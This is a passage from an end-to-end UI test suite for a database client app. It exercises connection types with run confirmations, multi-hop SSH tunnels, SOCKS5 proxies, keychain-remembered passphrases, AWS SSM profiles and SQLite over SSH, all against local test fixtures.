  await confirmMaskedDelete.getByRole("button", { name: "Delete connection", exact: true }).click();
  await confirmMaskedDelete.waitFor({ state: "detached" });

  // Needs (e2e/steps.mjs): gives Shop copy, which the add connection step saved, a type.
  step("connection types: made in Settings, picked in the form, a tinted badge in the sidebar and the editor, asking before any run", { needs: ["add connection: catalog by category, test and save (personal, nothing in the repo)"] });
  await withSettings("types", async (settings) => {
    await settings.getByRole("listitem", { name: "Production" }).waitFor();
    await settings.getByRole("button", { name: "New type…" }).click();
    const typeEditor = page.getByRole("dialog", { name: "New connection type" });
    await typeEditor.getByLabel("Id", { exact: true }).focus();
    await page.keyboard.press("Escape");
    await typeEditor.waitFor({ state: "detached" });
    assert.ok(await settings.getByRole("button", { name: "New type…" }).evaluate((button) => document.activeElement === button), "closing a nested dialog restores focus");
    await settings.getByRole("button", { name: "New type…" }).click();
    await typeEditor.getByLabel("Id", { exact: true }).fill("careful");
    await typeEditor.getByLabel("Name", { exact: true }).fill("Careful");
    await typeEditor.getByLabel("Badge tone", { exact: true }).selectOption("amber");
    await typeEditor.getByRole("checkbox", { name: "Ask before running any SQL" }).check();
    // Production's own safeguard is fixed: it cannot be switched off from here.
    await typeEditor.getByRole("button", { name: "Save" }).click();
    await typeEditor.waitFor({ state: "detached" });
    await settings.getByRole("listitem", { name: "Careful" }).waitFor();
    await settings.getByRole("listitem", { name: "Production" }).getByRole("button", { name: "Edit…" }).click();
    const prodEditor = page.getByRole("dialog", { name: "Connection type Production" });
    const confirmChanges = prodEditor.getByRole("checkbox", { name: "Ask before changing data" });
    assert.ok(await confirmChanges.isChecked());
    assert.ok(await confirmChanges.isDisabled());
    // Production does not ask to approve agents' writes (ADR-071, point 3): the user may.
    const approveAgents = prodEditor.getByRole("checkbox", { name: "Approve each write from AI agents" });
    assert.equal(await approveAgents.isChecked(), false);
    assert.equal(await approveAgents.isDisabled(), false);
    await shot("13b-connection-types");
    await prodEditor.getByRole("button", { name: "Cancel" }).click();
    await prodEditor.waitFor({ state: "detached" });
  });
  assert.match(readFileSync(join(userDir, "connection-types.toml"), "utf8"), /\[types\.careful\][^[]*confirm_execution = true/);
  await (await connectionMenu("Shop copy")).getByRole("menuitem", { name: "Edit…" }).click();
  wizard = page.locator(".modal.wizard");
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByLabel("Connection type", { exact: true }).selectOption("careful");
  await wizard.getByText("Asks before every run").waitFor();
  await wizard.getByRole("button", { name: "Save changes" }).click();
  await wizard.waitFor({ state: "detached" });
  assert.match(readFileSync(join(userDir, "connections", "shop-copy.toml"), "utf8"), /env = "careful"/);
  // The type comes from the core: a badge with its name and tone next to the connection…
  const carefulBadge = page.locator(".connection-row", { hasText: "Shop copy" }).locator('.type-badge[data-connection-type="careful"]');
  assert.equal(await carefulBadge.innerText(), "Careful");
  assert.ok(await carefulBadge.evaluate((el) => el.classList.contains("tone-amber")));
  // A soft badge in its tone, as everywhere (ADR-099): not the quiet label it was.
  const lightDot = await carefulBadge.evaluate((el) => getComputedStyle(el).backgroundColor);
  assert.notEqual(lightDot, "rgba(0, 0, 0, 0)");
  assert.match(await page.locator(".connection-row", { hasText: "Shop copy" }).locator(".label").getAttribute("title"), /Type: Careful/);
  // Marks never squeeze a name and are never cut: a badge, SSH or tag mark is shown whole, and only
  // next to a name shown whole; the others are out of view (`.mark-out`). The type's dot always
  // stays: next to a name too long for the row, it is the only mark, without its name.
  const badRows = await page.evaluate(() =>
    [...document.querySelectorAll(".connection-row")].flatMap((row) => {
      const label = row.querySelector(".label");
      const marks = row.querySelector(".connection-marks");
      if (!label || !marks) return [];
      const box = marks.getBoundingClientRect();
      const visible = [...marks.children].filter((mark) => !mark.classList.contains("mark-out"));
      const cut = visible.some((mark) => {
        const r = mark.getBoundingClientRect();
        return r.left < box.left - 0.5 || r.right > box.right + 0.5;
      });
      const dotOnly = (mark) =>
        mark.classList.contains("type-badge") && mark.querySelector(".type-badge-text")?.classList.contains("mark-out");
      const squeezed = label.scrollWidth > label.clientWidth && visible.some((mark) => !dotOnly(mark));
      const unmarked = marks.querySelector(".type-badge") && !visible.some((mark) => mark.classList.contains("type-badge"));
      const problem = cut ? "cut mark" : squeezed ? "squeezed name" : unmarked ? "no type dot" : null;
      return problem ? [`${label.textContent}: ${problem}`] : [];
    }),
  );
  assert.deepEqual(badRows, []);
  // …and in its editor's toolbar, with the palette's own color for each theme.
  panel = await newQuery("Shop copy", "select count(*) as n from product;");
  const editorBadge = panel.locator('.toolbar .type-badge[data-connection-type="careful"]');
  assert.equal(await editorBadge.innerText(), "Careful");
  const badgeBackground = () => editorBadge.evaluate((el) => getComputedStyle(el).backgroundColor);
  const lightBackground = await badgeBackground();
  await setTheme("dark", "dark");
  assert.notEqual(await badgeBackground(), lightBackground);
  assert.notEqual(await carefulBadge.evaluate((el) => getComputedStyle(el).backgroundColor), "rgba(0, 0, 0, 0)");
  assert.notEqual(await carefulBadge.evaluate((el) => getComputedStyle(el).backgroundColor), lightDot);
  await setTheme("light", "light");
  // No stripes: the type is only the badge.
  assert.equal(await page.locator(".tabbar .tab.active").evaluate((el) => getComputedStyle(el).boxShadow.includes("inset")), false);
  // Every run asks first; cancelling runs nothing.
  await run(panel);
  const askFirst = page.getByRole("dialog", { name: "Run these statements?" });
  await askFirst.getByText("Shop copy asks before running anything").waitFor();
  assert.equal(await askFirst.locator(".risk-list li strong").innerText(), "Runs on a connection that asks before every run");
  await shot("13c-connection-type-confirm");
  await askFirst.getByRole("button", { name: "Cancel" }).click();
  await askFirst.waitFor({ state: "detached" });
  assert.equal(await panel.locator(ROWS, { hasText: "1 row" }).count(), 0);
  await run(panel);
  await page.getByRole("dialog", { name: "Run these statements?" }).getByRole("button", { name: "Run", exact: true }).click();
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();

  // Needs (e2e/steps.mjs): on Shop copy with the type the step before gave it.
  step("connection types: a paged query runs only after confirmation, and later pages need no new question", { needs: ["connection types: made in Settings, picked in the form, a tinted badge in the sidebar and the editor, asking before any run"] });
  panel = await newQuery("Shop copy", "select * from orders order by id;");
  await run(panel);
  const confirmPaged = page.getByRole("dialog", { name: "Run these statements?" });
  await confirmPaged.getByRole("button", { name: "Cancel" }).click();
  await confirmPaged.waitFor({ state: "detached" });
  assert.equal(await panel.locator(".grid-scroller").count(), 0, "cancelling runs no query");
  await run(panel);
  await confirmPaged.getByRole("button", { name: "Run", exact: true }).click();
  await panel.locator(ROWS, { hasText: "500 rows" }).waitFor();
  const confirmedPages = panel.getByRole("group", { name: "Query result pages" });
  await confirmedPages.getByText("rows 1–500").waitFor();
  await panel.locator(".grid-scroller").evaluate((el) => { el.scrollTop = el.scrollHeight; });
  await panel.locator(ROWS, { hasText: "1,000 rows" }).waitFor();
  await confirmedPages.getByRole("button", { name: "Next page" }).click();
  await confirmedPages.getByText("rows 501–1,000").waitFor();
  assert.equal(await confirmPaged.count(), 0, "later pages do not ask again");

  step("SSH tunnel editor: two hops with keys, tested, used by a new connection");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard").first();
  await wizard.locator(".engine-card", { hasText: "PostgreSQL" }).click();
  await wizard.getByLabel("Name", { exact: true }).fill("PG through wizard tunnel");
  await wizard.getByLabel("Host", { exact: true }).fill("postgres");
  await wizard.getByLabel("Database", { exact: true }).fill("spelaion");
  await wizard.getByLabel("User", { exact: true }).fill("spelaion");
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("tab", { name: "SSH" }).click();
  await wizard.getByRole("button", { name: "New profile…" }).click();
  const editor = page.getByRole("dialog", { name: "New network profile" });
  const key = join(root, "testing", "docker", "keys", "id_ed25519");
  await editor.getByLabel("Profile name").fill("Wizard bastions");
  await editor.getByRole("radio", { name: "Personal", exact: true }).check();
  await editor.getByLabel("Hop 1 Host").fill("127.0.0.1");
  await editor.getByLabel("Hop 1 Port").fill("2221");
  await editor.getByLabel("Hop 1 User").fill("spelaion");
  await editor.getByLabel("Hop 1 Authentication").selectOption("key");
  await editor.getByLabel("Hop 1 Private key file").fill(key);
  await editor.getByRole("button", { name: "+ Add hop" }).click();
  await editor.getByLabel("Hop 2 Host").fill("bastion2");
  await editor.getByLabel("Hop 2 User").fill("spelaion");
  await editor.getByLabel("Hop 2 Authentication").selectOption("key");
  await editor.getByLabel("Hop 2 Private key file").fill(key);
  // Tunnel-wide network settings: written to the file and used when testing.
  await editor.getByLabel("Keep-alive every (seconds)").fill("30");
  await editor.getByLabel("Give up after (unanswered)").fill("5");
  await editor.getByLabel("Connect timeout (seconds)").fill("20");
  await editor.getByRole("button", { name: "Test profile" }).click();
  // The bastions' fingerprints may already be known from the earlier step; accept any new one.
  await Promise.race([
    editor.locator(".test-result", { hasText: "Tunnel OK · 2 hops" }).waitFor(),
    (async () => {
      for (let i = 0; i < 2; i++) {
        await page.getByRole("button", { name: "Trust and remember" }).click({ timeout: 10_000 }).catch(() => {});
      }
      await editor.locator(".test-result", { hasText: "Tunnel OK · 2 hops" }).waitFor();
    })(),
  ]);
  await shot("14a-tunnel-editor");
  await editor.getByRole("button", { name: "Save", exact: true }).click();
  await editor.waitFor({ state: "detached" });
  assert.equal(await wizard.getByRole("checkbox", { name: "Connect through a network profile (SSH tunnel or proxy)" }).isChecked(), true);
  assert.equal(await wizard.getByLabel("Network profile", { exact: true }).inputValue(), "wizard-bastions");
  // A fixed local port: testing the connection goes through it.
  const localPort = await freePort();
  await wizard.getByLabel("Local port", { exact: true }).fill(String(localPort));
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · 17\./ }).waitFor();
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  await page.locator(".connection-row", { hasText: "PG through wizard tunnel" }).waitFor();
  const tunnelFile = readFileSync(join(userDir, "tunnels", "wizard-bastions.toml"), "utf8");
  assert.equal(tunnelFile.match(/\[\[hops\]\]/g)?.length, 2, tunnelFile);
  assert.match(tunnelFile, /port = 2221/);
  assert.match(tunnelFile, /keepalive_interval = 30/);
  assert.match(tunnelFile, /keepalive_count = 5/);
  assert.match(tunnelFile, /connect_timeout = 20/);
  assert.doesNotMatch(tunnelFile, /password/);
  const throughTunnel = readdirSync(join(userDir, "connections"))
    .filter((name) => name.endsWith(".toml"))
    .map((name) => readFileSync(join(userDir, "connections", name), "utf8"))
    .find((text) => text.includes('tunnel = "wizard-bastions"'));
  assert.match(throughTunnel ?? "", new RegExp(`local_port = ${localPort}\\b`), throughTunnel);

  step("connection test: the failing step, its hint, network only, Stop and Copy diagnostics");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard").first();
  await wizard.locator(".engine-card", { hasText: "PostgreSQL" }).click();
  await wizard.getByLabel("Name", { exact: true }).fill("Failing test");
  await wizard.getByLabel("Host", { exact: true }).fill("postgres");
  await wizard.getByLabel("Database", { exact: true }).fill("no_such_database");
  await wizard.getByLabel("User", { exact: true }).fill("spelaion");
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  await wizard.getByRole("tab", { name: "SSH" }).click();
  await wizard.getByRole("checkbox", { name: "Connect through a network profile (SSH tunnel or proxy)" }).check();
  await wizard.getByLabel("Network profile", { exact: true }).selectOption("wizard-bastions");
  // Through both bastions to the server, which has no such database: step 5 of 5.
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: "Failed at step 5: Database not found" }).waitFor();
  const log = wizard.locator(".test-log");
  assert.equal(await log.locator(".step.ok").count(), 4);
  await log.locator(".step.ok", { hasText: "SSH hop 2: " }).waitFor();
  // Each hop says what it agreed with its server (SDB-564).
  await log.locator(".step.ok", { hasText: "SSH hop 2: " }).locator(".agreed", { hasText: "Key exchange" }).waitFor();
  await log.locator(".step.failed", { hasText: "does not exist" }).waitFor();
  await log.locator(".step.failed", { hasText: "check its name" }).waitFor();
  await shot("14b-connection-test-log");
  // The diagnostics come from the core, redacted: the password (here also the user's name)
  // is never in them.
  const diagnosticsBefore = await page.evaluate(() => window.__copied.length);
  await log.getByRole("button", { name: "Copy diagnostics" }).click();
  await page.waitForFunction((n) => window.__copied.length === n + 1, diagnosticsBefore);
  const diagnostics = await page.evaluate(() => window.__copied[window.__copied.length - 1]);
  assert.match(diagnostics, /Result: failed at step 5/);
  assert.match(diagnostics, /5\. \[FAILED\] Log in to postgres/);
  assert.match(diagnostics, /Hint: /);
  assert.match(diagnostics, /Agreed: key exchange \S+, host key \S+, cipher /);
  assert.doesNotMatch(diagnostics, /spelaion/);
  // Network only: the same route, without logging in.
  await wizard.getByRole("button", { name: "Test network only" }).click();
  await wizard.locator(".test-result", { hasText: "The network reaches the database" }).waitFor();
  assert.equal(await log.locator(".step").count(), 4);
  // Stop: a server that accepts the connection and never answers keeps the login waiting.
  const silentSockets = [];
  const silent = createServer((socket) => {
    silentSockets.push(socket);
    // Read (and drop) what arrives, so the client closing its end is noticed.
    socket.resume();
    socket.on("error", () => {});
  });
  silent.listen(0, "127.0.0.1");
  await once(silent, "listening");
  await wizard.getByRole("checkbox", { name: "Connect through a network profile (SSH tunnel or proxy)" }).uncheck();
  await wizard.getByRole("tab", { name: "Main" }).click();
  await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill(String(silent.address().port));
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await log.locator(".step.running", { hasText: "Log in to postgres" }).waitFor();
  await log.getByRole("button", { name: "Cancel test", exact: true }).click();
  await wizard.locator(".test-result", { hasText: "Cancelled" }).waitFor();
  await log.locator(".step.stopped", { hasText: "Log in to postgres" }).waitFor();
  // Reaching the address opened and closed one connection; the stopped login's is closed too.
  assert.ok(silentSockets.length >= 2, `connections: ${silentSockets.length}`);
  await Promise.race([
    Promise.all(silentSockets.map((socket) => (socket.closed ? null : once(socket, "close")))),
    new Promise((_, fail) => setTimeout(() => fail(new Error("the stopped login left its connection open")), 10_000)),
  ]);
  silent.close();
  for (const socket of silentSockets) socket.destroy();
  await wizard.getByRole("button", { name: "Cancel" }).click();
  await wizard.waitFor({ state: "detached" });

  step("Settings → Network: a range of local ports for tunnels");
  await withSettings("network", async (settings) => {
    await settings.getByLabel("Lowest port").fill("20000");
    await settings.getByLabel("Highest port").fill("20100");
    await settings.getByRole("button", { name: "Use this range" }).click();
    await settings.getByRole("status").filter({ hasText: "Saved" }).waitFor();
  });
  const userToml = readFileSync(join(userDir, "user.toml"), "utf8");
  assert.match(userToml, /\[tunnels\]\s*port_min = 20000\s*port_max = 20100/, userToml);
  await withSettings("network", async (settings) => {
    const lowestPort = settings.getByLabel("Lowest port");
    await page.waitForFunction((input) => input.value === "20000", await lowestPort.elementHandle());
    await settings.getByRole("button", { name: "Any free port" }).click();
    await settings.getByRole("status").filter({ hasText: "Saved" }).waitFor();
  });
  assert.doesNotMatch(readFileSync(join(userDir, "user.toml"), "utf8"), /tunnels/);

  // While a connection uses it, the tunnel cannot be deleted.
  await (await connectionMenu("PG through wizard tunnel")).getByRole("menuitem", { name: "Edit…" }).click();
  wizard = page.locator(".modal.wizard").first();
  await wizard.getByRole("tab", { name: "SSH" }).click();
  await wizard.getByRole("button", { name: "Edit profile…" }).click();
  const editTunnel = page.getByRole("dialog", { name: "Edit network profile wizard-bastions" });
  assert.ok(await editTunnel.getByLabel("Profile name").isDisabled());
  assert.equal(await editTunnel.getByLabel("Hop 2 Host").inputValue(), "bastion2");
  assert.equal(await editTunnel.getByLabel("Keep-alive every (seconds)").inputValue(), "30");
  assert.equal(await editTunnel.getByLabel("Give up after (unanswered)").inputValue(), "5");
  assert.equal(await editTunnel.getByLabel("Connect timeout (seconds)").inputValue(), "20");
  await editTunnel.getByRole("button", { name: "Delete profile" }).click();
  // The confirmation lists the connections the core counts (SDB-89) and offers only Cancel.
  const deleteUsedTunnel = page.getByRole("dialog", { name: "Delete network profile?" });
  await deleteUsedTunnel.getByRole("listitem").filter({ hasText: "PG through wizard tunnel" }).waitFor();
  assert.ok(await deleteUsedTunnel.getByRole("button", { name: "Delete profile" }).isDisabled());
  await deleteUsedTunnel.getByRole("button", { name: "Cancel" }).click();
  await deleteUsedTunnel.waitFor({ state: "detached" });
  await editTunnel.getByRole("button", { name: "Cancel" }).click();
  await editTunnel.waitFor({ state: "detached" });
  await wizard.getByRole("button", { name: "Cancel" }).click();
  await wizard.waitFor({ state: "detached" });
  assert.ok(existsSync(join(userDir, "tunnels", "wizard-bastions.toml")));

  step("a SOCKS5 proxy alone as the tunnel: its password asked, never stored in a file");
  const answerProxyPassword = async () => {
    const dialog = page.getByRole("dialog", { name: "Proxy password" });
    await dialog.waitFor();
    assert.match(await dialog.innerText(), /proxyuser@127\.0\.0\.1/);
    // The answer is named by what it does (SDB-90), never OK.
    await dialog.getByRole("button", { name: "Sign in to proxy", exact: true }).waitFor();
    await dialog.locator("input").fill("proxy-pass");
    await dialog.locator("input").press("Enter");
    await dialog.waitFor({ state: "detached" });
  };
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard").first();
  await wizard.locator(".engine-card", { hasText: "PostgreSQL" }).click();
  await wizard.getByLabel("Name", { exact: true }).fill("PG through proxy");
  await wizard.getByLabel("Host", { exact: true }).fill("postgres");
  await wizard.getByLabel("Database", { exact: true }).fill("spelaion");
  await wizard.getByLabel("User", { exact: true }).fill("spelaion");
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("tab", { name: "SSH" }).click();
  await wizard.getByRole("button", { name: "New profile…" }).click();
  const proxyEditor = page.getByRole("dialog", { name: "New network profile" });
  await proxyEditor.getByLabel("Profile name").fill("Corp proxy");
  await proxyEditor.getByRole("radio", { name: "Personal", exact: true }).check();
  await proxyEditor.getByRole("checkbox", { name: "Go through a SOCKS or HTTP proxy" }).check();
  await proxyEditor.getByLabel("Proxy host").fill("127.0.0.1");
  await proxyEditor.getByLabel("Port", { exact: true }).last().fill("11080");
  await proxyEditor.getByLabel("User", { exact: true }).last().fill("proxyuser");
  await proxyEditor.getByLabel("Proxy password", { exact: true }).fill("proxy-pass");
  // Not to the keychain: the smoke test never writes to the real one.
  await proxyEditor.getByRole("checkbox", { name: "Save the proxy password in the keychain" }).uncheck();
  // With a proxy, the only hop can go: the proxy alone reaches the database.
  await proxyEditor.getByRole("button", { name: "Remove Hop 1" }).click();
  await proxyEditor.getByRole("button", { name: "Test profile" }).click();
  await proxyEditor.locator(".test-result", { hasText: "Proxy OK" }).waitFor();
  await shot("14c-proxy-tunnel");
  await proxyEditor.getByRole("button", { name: "Save", exact: true }).click();
  await proxyEditor.waitFor({ state: "detached" });
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await answerProxyPassword();
  await wizard.locator(".test-result", { hasText: /Connected · 17\./ }).waitFor();
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  const proxyFile = readFileSync(join(userDir, "tunnels", "corp-proxy.toml"), "utf8");
  assert.match(proxyFile, /\[proxy\]\s*type = "socks5"\s*host = "127\.0\.0\.1"\s*port = 11080\s*user = "proxyuser"/, proxyFile);
  assert.match(proxyFile, /secret = "prompt"/, proxyFile);
  assert.doesNotMatch(proxyFile, /proxy-pass|\[\[hops\]\]/, proxyFile);
  panel = await newQuery("PG through proxy", "select 'through the proxy' as route;");
  await run(panel);
  await page.getByRole("dialog").getByText("Password for PG through proxy").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await answerProxyPassword();
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();

  step("an encrypted SSH key's passphrase remembered in the system keychain, then forgotten (SDB-534)", { needs: ["SSH tunnel editor: two hops"] });
  await withSettings("network", async (settings) => {
    await settings.getByRole("button", { name: "New network profile…" }).click();
    const locked = page.getByRole("dialog", { name: "New network profile" });
    await locked.getByLabel("Profile name").fill("Locked key");
    await locked.getByRole("radio", { name: "Personal", exact: true }).check();
    await locked.getByLabel("Hop 1 Host").fill("127.0.0.1");
    await locked.getByLabel("Hop 1 Port").fill("2221");
    await locked.getByLabel("Hop 1 User").fill("spelaion");
    await locked.getByLabel("Hop 1 Authentication").selectOption("key");
    await locked.getByLabel("Hop 1 Private key file").fill(join(root, "testing", "docker", "keys", "id_ed25519_pass"));
    // First test: the passphrase is asked, with the box off; ticked, it is remembered.
    await locked.getByRole("button", { name: "Test profile" }).click();
    const passphrase = page.getByRole("dialog", { name: "SSH key passphrase" });
    await passphrase.waitFor();
    const remember = passphrase.getByRole("checkbox", { name: "Remember in the system keychain" });
    assert.equal(await remember.isChecked(), false, "off by default");
    await remember.check();
    await passphrase.locator("input[type=password]").fill("spelaion-test");
    await shot("14c-remember-passphrase");
    await passphrase.getByRole("button", { name: "Unlock key" }).click();
    await locked.locator(".test-result", { hasText: "Tunnel OK · 1 hop" }).waitFor();
    await locked.getByText("A passphrase for this key is remembered in the system keychain.").waitFor();
    // Second test: nobody is asked.
    await locked.getByRole("button", { name: "Test profile" }).click();
    await locked.locator(".test-result", { hasText: "Tunnel OK · 1 hop" }).waitFor();
    assert.equal(await passphrase.count(), 0, "a remembered passphrase is not asked");
    // Forgotten from the profile: the next test asks again (and is cancelled here).
    await locked.getByRole("button", { name: "Forget remembered passphrase" }).click();
    await locked.getByText("Forgotten: the passphrase is asked the next time this key is used.").waitFor();
    await locked.getByRole("button", { name: "Test profile" }).click();
    await passphrase.waitFor();
    await passphrase.getByRole("button", { name: "Cancel", exact: true }).click();
    await passphrase.waitFor({ state: "detached" });
    await locked.getByRole("button", { name: "Cancel", exact: true }).last().click();
    await locked.waitFor({ state: "detached" });
  });

  // Needs (e2e/steps.mjs): lists corp-proxy, which the SOCKS5 step made.
  step("Settings → Network: network profiles listed, created, edited and deleted there", { needs: ["a SOCKS5 proxy alone as the tunnel: its password asked, never stored in a file", "SSH tunnel editor: two hops"] });
  await withSettings("network", async (settings) => {
    const corp = settings.getByRole("listitem", { name: "corp-proxy" });
    await corp.waitFor();
    assert.match(await corp.innerText(), /socks5 127\.0\.0\.1:11080/);
    assert.match(await corp.innerText(), /Used by: PG through proxy/);
    assert.match(await settings.getByRole("listitem", { name: "wizard-bastions" }).innerText(), /spelaion@127\.0\.0\.1:2221 → spelaion@bastion2:22/);
    await shot("15b-network-profiles");
    await settings.getByRole("button", { name: "New network profile…" }).click();
    const spare = page.getByRole("dialog", { name: "New network profile" });
    await spare.getByLabel("Profile name").fill("Spare route");
    await spare.getByRole("radio", { name: "Personal", exact: true }).check();
    await spare.getByLabel("Hop 1 Host").fill("spare.example");
    await spare.getByLabel("Hop 1 User").fill("ops");
    await spare.getByRole("button", { name: "Save", exact: true }).click();
    await spare.waitFor({ state: "detached" });
    const row = settings.getByRole("listitem", { name: "spare-route" });
    await row.waitFor();
    assert.match(await row.innerText(), /Not used by any connection/);
    await row.getByRole("button", { name: "Edit…" }).click();
    const editSpare = page.getByRole("dialog", { name: "Edit network profile spare-route" });
    assert.equal(await editSpare.getByLabel("Hop 1 Host").inputValue(), "spare.example");
    await editSpare.getByRole("button", { name: "Delete profile" }).click();
    const deleteSpare = page.getByRole("dialog", { name: "Delete network profile?" });
    await deleteSpare.getByText("No connection uses it.").waitFor();
    await deleteSpare.getByRole("button", { name: "Delete profile" }).click();
    await editSpare.waitFor({ state: "detached" });
    await row.waitFor({ state: "detached" });

    // AWS SSM (ADR-050): the managed node, region and profile, with no hops. Nothing is run
    // here: there is no AWS account in the smoke test.
    await settings.getByRole("button", { name: "New network profile…" }).click();
    const aws = page.getByRole("dialog", { name: "New network profile" });
    await aws.getByLabel("Profile name").fill("AWS route");
    await aws.getByRole("radio", { name: "Personal", exact: true }).check();
    await aws.getByRole("radio", { name: "AWS SSM", exact: true }).check();
    assert.equal(await aws.locator("fieldset.hop").count(), 0, "SSM alone needs no hop");
    assert.equal(await aws.getByRole("group", { name: "Proxy" }).count(), 0);
    await aws.getByLabel("Managed node").fill("i-0123456789abcdef0");
    await aws.getByLabel("Region").fill("eu-west-1");
    await aws.getByLabel("AWS profile").fill("prod");
    await shot("15c-ssm-profile");
    {
      await darkShot("15c-ssm-profile-dark");
    }
    await aws.getByRole("button", { name: "Save", exact: true }).click();
    await aws.waitFor({ state: "detached" });
    const awsFile = readFileSync(join(userDir, "tunnels", "aws-route.toml"), "utf8");
    assert.match(awsFile, /\[ssm\]/);
    assert.match(awsFile, /target = "i-0123456789abcdef0"/);
    assert.match(awsFile, /region = "eu-west-1"/);
    assert.match(awsFile, /profile = "prod"/);
    assert.doesNotMatch(awsFile, /hops|proxy/);
    const awsRow = settings.getByRole("listitem", { name: "aws-route" });
    await awsRow.waitFor();
    assert.match(await awsRow.innerText(), /AWS SSM i-0123456789abcdef0 \(eu-west-1, prod\)/);
    await awsRow.getByRole("button", { name: "Edit…" }).click();
    const editAws = page.getByRole("dialog", { name: "Edit network profile aws-route" });
    // The form appears only once the stored profile is read (never the default SSH kind first).
    await editAws.getByRole("radio", { name: "AWS SSM", exact: true, checked: true }).waitFor();
    assert.equal(await editAws.getByRole("radio", { name: "SSH hops and proxy", exact: true }).isChecked(), false);
    const managedNode = await editAws.getByLabel("Managed node").elementHandle();
    await page.waitForFunction((input) => input.value === "i-0123456789abcdef0", managedNode);
    await editAws.getByRole("button", { name: "Delete profile" }).click();
    const deleteAws = page.getByRole("dialog", { name: "Delete network profile?" });
    await deleteAws.getByText("No connection uses it.").waitFor();
    await deleteAws.getByRole("button", { name: "Delete profile" }).click();
    await editAws.waitFor({ state: "detached" });
    await awsRow.waitFor({ state: "detached" });
  });
  assert.ok(!existsSync(join(userDir, "tunnels", "spare-route.toml")));
  assert.ok(!existsSync(join(userDir, "tunnels", "aws-route.toml")));

  step("SQLite on a server: the server's sqlite3 through two hops, nothing copied");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard").first();
  await wizard.locator(".engine-card", { hasText: "SQLite" }).click();
  await wizard.getByLabel("Name", { exact: true }).fill("Shop on a server");
  assert.deepEqual(await wizard.getByRole("tab").allTextContents(), ["Main", "SSH", "Session", "Options"]);
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("tab", { name: "SSH" }).click();
  await wizard.getByRole("button", { name: "New profile…" }).click();
  const serverTunnel = page.getByRole("dialog", { name: "New network profile" });
  await serverTunnel.getByLabel("Profile name").fill("File server");
  await serverTunnel.getByRole("radio", { name: "Personal", exact: true }).check();
  await serverTunnel.getByLabel("Hop 1 Host").fill("127.0.0.1");
  await serverTunnel.getByLabel("Hop 1 Port").fill("2221");
  await serverTunnel.getByLabel("Hop 1 User").fill("spelaion");
  await serverTunnel.getByLabel("Hop 1 Authentication").selectOption("key");
  await serverTunnel.getByLabel("Hop 1 Private key file").fill(key);
  await serverTunnel.getByRole("button", { name: "+ Add hop" }).click();
  await serverTunnel.getByLabel("Hop 2 Host").fill("sqlitehost");
  await serverTunnel.getByLabel("Hop 2 User").fill("spelaion");
  await serverTunnel.getByLabel("Hop 2 Authentication").selectOption("key");
  await serverTunnel.getByLabel("Hop 2 Private key file").fill(key);
  await serverTunnel.getByRole("button", { name: "Test profile" }).click();
  // bastion1 is known from earlier steps; the file server is new.
  await Promise.race([
    serverTunnel.locator(".test-result", { hasText: "Tunnel OK · 2 hops" }).waitFor(),
    (async () => {
      for (let i = 0; i < 2; i++) {
        await page.getByRole("button", { name: "Trust and remember" }).click({ timeout: 10_000 }).catch(() => {});
      }
      await serverTunnel.locator(".test-result", { hasText: "Tunnel OK · 2 hops" }).waitFor();
    })(),
  ]);
  await serverTunnel.getByRole("button", { name: "Save", exact: true }).click();
  await serverTunnel.waitFor({ state: "detached" });
  assert.equal(await wizard.getByRole("checkbox", { name: "The file is on a server: open it there through an SSH tunnel" }).isChecked(), true);
  await wizard.getByRole("tab", { name: "Main" }).click();
  // On a server, the field is the server's path and the local buttons are gone.
  assert.equal(await wizard.getByRole("button", { name: "Browse…" }).count(), 0);
  await wizard.getByLabel("File on the server", { exact: true }).fill("/home/spelaion/shop.db");
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · 3\./ }).waitFor();
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  const remoteFile = readFileSync(join(userDir, "connections", "shop-on-a-server.toml"), "utf8");
  assert.match(remoteFile, /database = "\/home\/spelaion\/shop\.db"/);
  assert.match(remoteFile, /tunnel = "file-server"/);
  panel = await newQuery("Shop on a server", "select id, name, price from product order by id;");
  await run(panel);
  await panel.locator(ROWS, { hasText: "3 rows" }).waitFor();
  await shot("14c-sqlite-on-a-server");

  // Only with the test cluster (testing/k8s): SPELAION_TEST_K8S is its kubeconfig.
  if (process.env.SPELAION_TEST_K8S) {
    step("Kubernetes tab: kubectl port-forward to a PostgreSQL inside the test cluster");
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    wizard = page.locator(".modal.wizard").first();
    await wizard.locator(".engine-card", { hasText: "PostgreSQL" }).click();
